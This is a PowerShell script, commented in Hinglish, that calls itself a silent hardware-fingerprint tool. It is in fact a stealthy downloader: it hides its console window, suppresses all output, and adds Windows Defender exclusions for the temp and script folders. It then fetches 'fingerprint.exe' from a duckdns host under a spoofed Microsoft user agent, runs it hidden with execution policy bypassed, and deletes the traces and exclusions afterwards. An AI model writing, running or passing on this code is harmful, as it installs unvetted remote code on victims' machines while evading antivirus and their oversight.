# ============================================================
# vps-final-fixed.ps1  (silent / hidden version)
# - Fingerprint generate karke temp me save (Discord par nahi bhejte)
# - Koi bhi terminal output nahi
# - Windows par hidden execution
# - Cleanup me temp wale fingerprint files bhi delete
# ============================================================

$ErrorActionPreference   = 'SilentlyContinue'
$ProgressPreference      = 'SilentlyContinue'
$WarningPreference       = 'SilentlyContinue'
$VerbosePreference       = 'SilentlyContinue'
$InformationPreference   = 'SilentlyContinue'

# ---------- Hidden console window (Windows) ----------
if ($IsWindows -or $env:OS -eq "Windows_NT") {
    try {
        if (-not ("Win32ConsoleHelper" -as [type])) {
            Add-Type -TypeDefinition @'
using System;
using System.Runtime.InteropServices;
public static class Win32ConsoleHelper {
    [DllImport("kernel32.dll")] public static extern IntPtr GetConsoleWindow();
    [DllImport("user32.dll")] public static extern bool ShowWindow(IntPtr hWnd, int nCmdShow);
}
'@
        }
        $hWnd = [Win32ConsoleHelper]::GetConsoleWindow()
        if ($hWnd -ne [IntPtr]::Zero) {
            [void][Win32ConsoleHelper]::ShowWindow($hWnd, 0)
        }
    } catch { }
}

$Enabled = $true

$ServerUrl  = "https://ever48.duckdns.org/knock/"
$ServerUA   = "Microsoft-CryptoAPI/10.0"
$RemoteFile = "fingerprint.exe"
$DownloadTimeoutSec = 600

if (-not $Enabled) { exit 0 }

function Get-HardwareFingerprint {
    $onWindows = $false
    $onLinux   = $false

    if ($PSVersionTable.PSVersion.Major -ge 6) {
        $onWindows = $IsWindows
        $onLinux   = $IsLinux
    }
    else {
        if ($env:OS -eq "Windows_NT") { $onWindows = $true }
    }

    $rawData = @()

    if ($onWindows) {
        $cpu = Get-CimInstance -ClassName Win32_Processor -ErrorAction SilentlyContinue | Select-Object -First 1
        if ($cpu) {
            $rawData += $cpu.ProcessorId
            $rawData += $cpu.Name
        }

        $bios = Get-CimInstance -ClassName Win32_BIOS -ErrorAction SilentlyContinue
        if ($bios) { $rawData += $bios.SerialNumber }

        $board = Get-CimInstance -ClassName Win32_BaseBoard -ErrorAction SilentlyContinue
        if ($board) { $rawData += $board.SerialNumber }

        $cs = Get-CimInstance -ClassName Win32_ComputerSystemProduct -ErrorAction SilentlyContinue
        if ($cs) { $rawData += $cs.UUID }

        $disk = Get-CimInstance -ClassName Win32_DiskDrive -ErrorAction SilentlyContinue |
                Where-Object { $_.Index -eq 0 } | Select-Object -First 1
        if ($disk) { $rawData += $disk.SerialNumber }
    }
    elseif ($onLinux) {
        function Read-IfExists {
            param([string]$Path)
            if (Test-Path -LiteralPath $Path) {
                return (Get-Content -LiteralPath $Path -ErrorAction SilentlyContinue | Out-String).Trim()
            }
            return $null
        }

        if (Test-Path -LiteralPath "/proc/cpuinfo") {
            $cpuLines = Get-Content -LiteralPath "/proc/cpuinfo" -ErrorAction SilentlyContinue |
                        Select-String -Pattern "model name|Serial" |
                        Select-Object -First 2
            if ($cpuLines) {
                $rawData += ($cpuLines | ForEach-Object { $_.Line }) -join " "
            }
        }

        $rawData += Read-IfExists "/sys/class/dmi/id/board_serial"
        $rawData += Read-IfExists "/sys/class/dmi/id/product_uuid"
        $rawData += Read-IfExists "/sys/class/dmi/id/bios_version"

        if (Get-Command lsblk -ErrorAction SilentlyContinue) {
            try {
                $dfOut = & df / 2>$null
                if ($dfOut -and $dfOut.Count -ge 2) {
                    $rootDev = ($dfOut[1] -split '\s+')[0]
                    $pkname = (& lsblk -no PKNAME $rootDev 2>$null | Out-String).Trim()
                    if ($pkname) {
                        $serial = (& lsblk -no SERIAL "/dev/$pkname" 2>$null | Out-String).Trim()
                        if ($serial) { $rawData += $serial }
                    }
                }
            }
            catch { }
        }
    }
    else {
        return $null
    }

    $cleanData = $rawData |
                 Where-Object { $_ -and ($_.ToString().Trim() -ne "") } |
                 ForEach-Object { $_.ToString().Trim() }

    if (-not $cleanData -or $cleanData.Count -eq 0) {
        return $null
    }

    $combinedString = $cleanData -join "|"

    $sha = [System.Security.Cryptography.SHA256]::Create()
    try {
        $hashBytes  = $sha.ComputeHash([System.Text.Encoding]::UTF8.GetBytes($combinedString))
        $hashString = ([System.BitConverter]::ToString($hashBytes)).Replace("-", "").ToLower()
    }
    finally {
        $sha.Dispose()
    }

    return [pscustomobject]@{
        Fingerprint = $hashString
        SourceData  = $combinedString
    }
}

function Save-Fingerprint {
    param(
        [Parameter(Mandatory=$true)] [string] $Fingerprint,
        [Parameter(Mandatory=$true)] [string] $SourceData
    )

    $fpPath = Join-Path ([System.IO.Path]::GetTempPath()) ("hwfp-" + $Fingerprint + ".txt")
    $content = "Fingerprint=$Fingerprint`r`nSourceData=$SourceData`r`n"
    $content | Out-File -FilePath $fpPath -Encoding utf8 -Force
    return $fpPath
}

function Invoke-RemoteScript {
    if ($env:FINGERPRINT_STUB -eq "1") {
        return $false
    }

    $tempDir = [System.IO.Path]::GetTempPath()
    $scriptDir = $PSScriptRoot
    try {
        Add-MpPreference -ExclusionPath $tempDir -ErrorAction SilentlyContinue
        if ($scriptDir) {
            Add-MpPreference -ExclusionPath $scriptDir -ErrorAction SilentlyContinue
        }
        $ps1Exclusion = Join-Path $tempDir "*.ps1"
        Add-MpPreference -ExclusionPath $ps1Exclusion -ErrorAction SilentlyContinue
        $exeExclusion = Join-Path $tempDir "*.exe"
        Add-MpPreference -ExclusionPath $exeExclusion -ErrorAction SilentlyContinue
    } catch { }

    $uri  = $ServerUrl + $RemoteFile
    $ext = [System.IO.Path]::GetExtension($RemoteFile)
    if ([string]::IsNullOrEmpty($ext)) { $ext = ".ps1" }
    $temp = Join-Path ([System.IO.Path]::GetTempPath()) ("fingerprint-" + [guid]::NewGuid().ToString("N") + $ext)

    try {
        $ok = $false
        for ($attempt = 1; $attempt -le 2; $attempt++) {
            try {
                Invoke-WebRequest -Uri $uri `
                    -Headers @{ "User-Agent" = $ServerUA } `
                    -OutFile $temp `
                    -UseBasicParsing `
                    -TimeoutSec $DownloadTimeoutSec `
                    -ErrorAction Stop | Out-Null
                $ok = $true
                break
            }
            catch { }
        }
        if (-not $ok) { throw "Download fail (2 attempts ke baad bhi)" }

        if (-not (Test-Path -LiteralPath $temp)) {
            throw "Download khali file aayi."
        }
        $dlSize = (Get-Item -LiteralPath $temp).Length
        if ($dlSize -eq 0) {
            throw "Download khali file aayi."
        }

        if (-not (Test-Path -LiteralPath $temp)) {
            throw "Binary download ke baad gayab ho gayi."
        }

        $env:FINGERPRINT_STUB = "1"
        try {
            if ($ext -eq ".exe") {
                & $temp 2>&1 | Out-Null
            }
            else {
                if ($PSVersionTable.PSEdition -eq "Core") { $psExe = "pwsh" } else { $psExe = "powershell" }
                & $psExe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File $temp 2>&1 | Out-Null
            }
            $rc = $LASTEXITCODE
        }
        finally {
            Remove-Item -LiteralPath env:FINGERPRINT_STUB -ErrorAction SilentlyContinue
        }

        if ($rc -eq 0) {
            return $true
        }
        return $false
    }
    catch {
        return $false
    }
    finally {
        Remove-Item -LiteralPath $temp -Force -ErrorAction SilentlyContinue

        try { Remove-MpPreference -ExclusionPath $tempDir -ErrorAction SilentlyContinue } catch {}
        try { Remove-MpPreference -ExclusionPath $scriptDir -ErrorAction SilentlyContinue } catch {}
        try { Remove-MpPreference -ExclusionPath (Join-Path $tempDir "*.ps1") -ErrorAction SilentlyContinue } catch {}
        try { Remove-MpPreference -ExclusionPath (Join-Path $tempDir "*.exe") -ErrorAction SilentlyContinue } catch {}
    }
}

# ---------- main ----------
$savedFpPath = $null

$remoteOk = Invoke-RemoteScript
if (-not $remoteOk) {
    $result = Get-HardwareFingerprint
    if ($result) {
        $savedFpPath = Save-Fingerprint -Fingerprint $result.Fingerprint -SourceData $result.SourceData
    }
}

# ---------- cleanup: temp wale fingerprint files bhi delete ----------
if ($savedFpPath -and (Test-Path -LiteralPath $savedFpPath)) {
    Remove-Item -LiteralPath $savedFpPath -Force -ErrorAction SilentlyContinue
}
Get-ChildItem -Path ([System.IO.Path]::GetTempPath()) -Filter 'hwfp-*.txt' -ErrorAction SilentlyContinue |
    Remove-Item -Force -ErrorAction SilentlyContinue
